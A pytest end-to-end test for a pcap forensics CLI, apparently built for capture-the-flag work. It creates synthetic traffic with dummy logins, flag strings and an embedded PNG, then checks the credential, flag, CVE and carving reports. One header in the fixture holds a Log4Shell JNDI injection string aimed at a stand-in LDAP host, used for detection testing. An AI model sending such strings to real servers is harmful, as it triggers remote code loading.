"""End-to-end check: build a capture, run the CLI on it, read the reports."""
import base64
import csv
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

pytest.importorskip("scapy")
from scapy.all import IP, TCP, Ether, Raw, wrpcap

SCRIPT = Path(__file__).resolve().parent.parent / "pcapxploit.py"
CLIENT, SERVER = "203.0.113.9", "192.168.1.10"
PNG = b"\x89PNG\r\n\x1a\n" + b"A" * 40 + b"IEND\xaeB`\x82"

pytestmark = pytest.mark.skipif(shutil.which("tshark") is None, reason="tshark not installed")


class Stream:
    def __init__(self, packets, sport, dport):
        self.packets, self.sport, self.dport = packets, sport, dport
        self.cseq, self.sseq = 1000, 5000
        self._add(CLIENT, SERVER, sport, dport, "S", 999, 0)
        self._add(SERVER, CLIENT, dport, sport, "SA", 4999, 1000)
        self._add(CLIENT, SERVER, sport, dport, "A", 1000, 5000)

    def _add(self, src, dst, sport, dport, flags, seq, ack, data=b""):
        packet = Ether() / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags=flags, seq=seq, ack=ack)
        self.packets.append(packet / Raw(data) if data else packet)

    def client(self, data):
        self._add(CLIENT, SERVER, self.sport, self.dport, "PA", self.cseq, self.sseq, data)
        self.cseq += len(data)

    def server(self, data):
        self._add(SERVER, CLIENT, self.dport, self.sport, "PA", self.sseq, self.cseq, data)
        self.sseq += len(data)

    def post(self, body, status):
        self.client(b"POST /login HTTP/1.1\r\nHost: v\r\nContent-Length: %d\r\n\r\n" % len(body) + body)
        self.server(b"HTTP/1.1 " + status + b"\r\nContent-Length: 2\r\n\r\nok")


def rows(path):
    with open(path, encoding="utf-8", newline="") as f:
        return list(csv.DictReader(f))


@pytest.fixture(scope="module")
def pcap(tmp_path_factory):
    packets = []

    web = Stream(packets, 40001, 80)
    web.post(b"username=admin&password=wrong1", b"401 Unauthorized")
    web.post(b"username=admin&password=S3cret", b"200 OK")
    Stream(packets, 40002, 80).post(b'{"username":"bob","password":"jsonpw"}', b"200 OK")

    basic = Stream(packets, 40003, 80)
    basic.client(b"GET /?q=flag{in_uri} HTTP/1.1\r\nHost: v\r\nUser-Agent: ${jndi:ldap://e/a}\r\n"
                 b"Authorization: Basic " + base64.b64encode(b"root:toor") + b"\r\n\r\n")
    basic.server(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")

    ftp = Stream(packets, 40010, 21)
    ftp.client(b"USER ftpuser\r\n")
    ftp.server(b"331 password\r\n")
    ftp.client(b"PASS ftppass\r\n")
    ftp.server(b"230 ok\r\n")

    smtp = Stream(packets, 40020, 25)
    smtp.server(b"220 mail ESMTP\r\n")
    smtp.client(b"AUTH PLAIN " + base64.b64encode(b"\0u@example.com\0mailpass") + b"\r\n")
    smtp.server(b"235 ok\r\n")

    raw = Stream(packets, 40030, 9009)
    raw.client(b"\x00hello flag{in_payload} bye\x00")
    raw.client(b"junk" + PNG + b"junk")

    path = tmp_path_factory.mktemp("pcap") / "sample.pcap"
    wrpcap(str(path), packets)
    return path


def run_tool(pcap, out, *args):
    subprocess.run([sys.executable, str(SCRIPT), str(pcap), "flag", "-o", str(out), *args],
                   check=True, capture_output=True, text=True)
    return out


def test_full_run(pcap, tmp_path):
    out = run_tool(pcap, tmp_path / "out", "--carve-files")

    logins = {(r["protocol"], r["username"], r["password"], r["success"])
              for r in rows(out / "30_creds" / "authentication_attempts.csv")}
    assert logins == {
        ("http-post", "admin", "wrong1", "NO"),
        ("http-post", "admin", "S3cret", "YES"),
        ("http-post", "bob", "jsonpw", "YES"),
        ("http-basic", "root", "toor", "YES"),
        ("ftp", "ftpuser", "ftppass", "YES"),
        ("smtp", "u@example.com", "mailpass", "YES"),
    }
    assert {r["flag"] for r in rows(out / "90_flags" / "flags_detected.csv")} == {"flag{in_uri}", "flag{in_payload}"}
    assert {r["cve_id"] for r in rows(out / "70_anomalies" / "cve_detections.csv")} == {"CVE-2021-44228"}
    assert all(float(r["timestamp"]) > 0 for r in rows(out / "70_anomalies" / "attack_timeline.csv"))
    assert [p.read_bytes() for p in (out / "41_hidden").glob("*.png")] == [PNG]
    assert any((out / "40_files" / "http").iterdir())


def test_quick_skips_export_and_carving(pcap, tmp_path):
    out = run_tool(pcap, tmp_path / "out", "--carve-files", "--quick")
    assert not list((out / "41_hidden").iterdir())
    assert not list((out / "40_files").iterdir())
